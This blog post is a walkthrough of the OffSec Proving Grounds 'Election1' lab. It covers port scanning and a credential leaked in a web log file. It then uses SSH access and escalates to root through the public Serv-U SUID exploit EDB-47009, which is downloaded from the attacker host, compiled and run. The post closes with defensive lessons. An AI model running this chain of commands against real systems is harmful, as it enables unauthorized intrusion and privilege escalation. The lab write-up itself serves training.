---
layout: post
title: "Offsec Proving Grounds - Election1 Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-16
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, election-app, log-file-creds, serv-u, cve-2019-12181, suid, edb-47009]
img: ":2026-11-16-election1/thumbnail.png"
image_viewer_on: true
image_lazy_loader_on: true
---

IP: 192.168.138.211
Kali: 192.168.45.188

## Overview

Election1 is an Intermediate-rated Linux box on OffSec Proving Grounds that chains two distinct weaknesses:
a web application that leaks credentials in a plaintext log file, and a Serv-U FTP server binary
carrying a SUID bit that makes it exploitable without any network interaction at all. Neither
vulnerability is subtle — the log file is world-readable over HTTP, and the SUID Serv-U binary
has a public exploit (CVE-2019-12181 / EDB-47009) that compiles and runs in under a minute.
What makes this machine instructive is that both misconfigurations are entirely avoidable, and
understanding why they exist is as important as knowing how to abuse them.

## Vulnerabilities

| Vulnerability | Service | Impact |
|---|---|---|
| Credentials in application log | HTTP /election/admin/logs/system.log | SSH access as love |
| Serv-U 15.1.6 SUID binary (CVE-2019-12181) | /usr/local/Serv-U/Serv-U | root |

## Attack Chain

1. Nmap → ports 22 (SSH), 80 (HTTP/Apache)
2. `robots.txt` → `/election`, `/wordpress`, `/admin`, `/user`
3. eLection 2.0 app at `/election/` — candidate "Love" visible
4. `/election/admin/logs/system.log` → `love:P@$$w0rd@123`
5. SSH as love → linPEAS → `/usr/local/Serv-U/Serv-U` SUID root
6. EDB-47009 (CVE-2019-12181) → compiled on target → uid=0 root shell

---

# Reconnaissance

## Port Scan

The first thing I do on any new target is a full port scan. Using rustscan with an aggressive
Nmap follow-up pass lets me cover the entire port range quickly while still pulling service
version and default script output in one shot.

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 7.6p1 Ubuntu |
| 80 | HTTP | Apache 2.4.29 (Ubuntu) |

Two open ports. This is a minimal attack surface: SSH is almost never the initial entry point on
a lab box unless there is a known credential or key in play, so the HTTP service on port 80
becomes the immediate focus. Apache 2.4.29 on Ubuntu is a production-era build — nothing
inherently vulnerable in the web server itself, but it tells me the OS is likely Ubuntu 18.04
Bionic, which will matter when evaluating local exploits later.

---

# Enumeration

## robots.txt

Before touching a directory fuzzer, I always check `robots.txt` manually. It is a legitimate
configuration file, not a security control, and developers routinely list sensitive or
administrative paths in it to tell search engines to stay away — which also tells attackers
exactly where to look.

```text
/admin
/wordpress
/user
/election
```

Four disallowed paths. The presence of `/wordpress` tells me there may be a CMS running
alongside whatever custom application lives at `/election`. The `/admin` and `/user` paths
suggest the custom app has role-separated interfaces. I make note of all four but start with
`/election` because that name is specific rather than generic.

## eLection 2.0 Application

Browsing to `http://election1/election/` reveals a web-based election management system —
specifically the **eLection 2.0** platform by Tripath Projects. The front page lists a candidate
named "Love," which immediately anchors a probable username for later.

Web-based voting and administration systems are frequently under-hardened. They are often
deployed once, left unpatched, and not subjected to the same scrutiny as internet-facing
e-commerce or authentication systems. The first question is always: does this application have
a known vulnerability, and does it expose anything by default?

## Credential Leak in Application Log

The application's admin panel has a logs directory accessible without authentication:

```bash
curl -s http://election1/election/admin/logs/system.log
```

```text
[20-01-01 00:00:00] Assigned Password for the user love: P@$$w0rd@123
```

This is the core vulnerability. The eLection 2.0 application writes assigned passwords to a
plaintext log file, and that log file is served directly over HTTP with no access control. Any
unauthenticated visitor who knows the path — or who stumbles across it during directory
enumeration — can read every credential the system has ever logged.

Notice how the log format makes this immediately actionable: `Assigned Password for the user love`
gives us both the username (`love`, matching the candidate name on the front page) and the
password in a single line. No cracking, no guessing, no brute-force required.

## Users and Credentials

| User | Password | Source |
|---|---|---|
| love | `P@$$w0rd@123` | /election/admin/logs/system.log |

---

# Exploitation — Initial Foothold

With a valid credential in hand, SSH is the natural next step. OpenSSH 7.6p1 has no relevant
unauthenticated vulnerabilities, so the credential is the only key that opens this door.

```bash
ssh love@192.168.138.211
# password: P@$$w0rd@123
```

The login succeeds and drops a shell as the `love` user. This is what credential reuse looks
like in practice — the application account and the system account share the same password, a
pattern that is extremely common in environments where the same person configured both. From
an attacker's perspective it is a gift; from a defender's, it is a critical boundary collapse
between application-layer identity and OS-layer access.

---

# Privilege Escalation

## Serv-U 15.1.6 SUID — CVE-2019-12181 (EDB-47009)

With a low-privilege shell, the standard next move is to run a local enumeration script.
LinPEAS is my go-to because it checks SUID binaries, world-writable paths, running services,
kernel version, and scheduled tasks in a single sweep.

```bash
# Transfer and run linPEAS
wget http://192.168.45.188/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

LinPEAS flags two interesting items related to Serv-U:

1. `/usr/local/Serv-U/Serv-U` — SUID bit set, owned by root
2. `/usr/local/Serv-U/Scripts/runasroot.sh` — world-writable

The world-writable `runasroot.sh` is an interesting secondary path: if Serv-U executes that
script with elevated privileges, writing a payload into it could yield root. However, that
method requires Serv-U to actually invoke the script, which introduces timing uncertainty and
may require a service restart trigger. The SUID binary is a cleaner, more deterministic target.

**CVE-2019-12181** is a local privilege escalation vulnerability in Serv-U FTP Server versions
up to and including 15.1.6.0. The SUID binary runs with effective root privileges. The exploit
(EDB-47009, authored by Paulos Yibelo) abuses this by crafting a specially constructed argument
that causes the SUID binary to execute an attacker-controlled command as root. Because the
binary carries the SUID bit and is owned by root, the kernel grants it root effective UID before
it even begins executing — the exploit then leverages that inherited privilege to spawn a shell.

The public C exploit is straightforward to compile and execute on the target, provided GCC is
available. On Ubuntu systems, GCC is often installed by default or trivially added.

**On Kali — serve the exploit:**

```bash
searchsploit -m 47009   # copy exploit to current directory
python3 -m http.server 80
```

**On target — download, compile, and execute:**

```bash
wget http://192.168.45.188/47009.c
gcc 47009.c -o servu
./servu
# uid=0(root)
```

The exploit drops a root shell immediately. This is what a confirmed SUID vulnerability against
a known-vulnerable binary version looks like — no race condition, no heap spray, no memory
corruption complexity. The vulnerability is architectural: a binary that should not carry the
SUID bit does, and a public exploit exists to abuse exactly that configuration.

---

# Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

---

# What I Learned

**Application logs are attack surface.** The credential leak in `system.log` is not a subtle
bug — it is the application actively recording secrets to disk and then serving that disk path
over unauthenticated HTTP. The lesson is that log files should never contain credentials, and
web server configurations should explicitly deny access to any directory containing application
logs. The `robots.txt` entry for `/election` essentially handed an attacker the starting point
for finding the admin panel and its logs.

**SUID binaries are high-value linPEAS findings.** When an enumeration script surfaces a SUID
binary that is not a standard system utility, the immediate question is: what version is this,
and does a public exploit exist? In this case, the Serv-U version was current enough to be
identified by name but old enough to carry a known CVE. Keeping third-party software updated
and auditing SUID permissions after installation are both controls that would have prevented
this escalation.

**Credential reuse collapses privilege boundaries.** The `love` user's application password
being valid for SSH is not a coincidence — it is a pattern. When the same person sets up an
application account and a system account, they tend to use the same password. Defenders should
enforce separate credentials for application and system access, and consider whether application
accounts need OS-level accounts at all.

**The world-writable `runasroot.sh` is an alternate path worth documenting.** If the SUID
exploit had failed — perhaps due to a patched binary or a different version — the writable
script would have been the next attempt. Understanding both paths forces you to think about
why the environment is configured this way, not just which exploit fires first.

---

# References

- **CVE-2019-12181** — Serv-U FTP Server 15.1.6.0 Local Privilege Escalation.
  NVD entry: <https://nvd.nist.gov/vuln/detail/CVE-2019-12181>
- **EDB-47009** — Serv-U FTP Server 15.1.6 — Local Privilege Escalation (C).
  Exploit-DB: <https://www.exploit-db.com/exploits/47009>
  Author: Paulos Yibelo.
- **eLection 2.0** — Tripath Projects Web Based Election System.
  Credential logging behavior — no public CVE assigned at time of writing.
- **LinPEAS** — Linux Privilege Escalation Awesome Script.
  carlospolop/PEASS-ng: <https://github.com/carlospolop/PEASS-ng>
- **GTFOBins — SUID reference.**
  <https://gtfobins.github.io/>
- **rustscan** — Modern port scanner.
  RustScan/RustScan: <https://github.com/RustScan/RustScan>
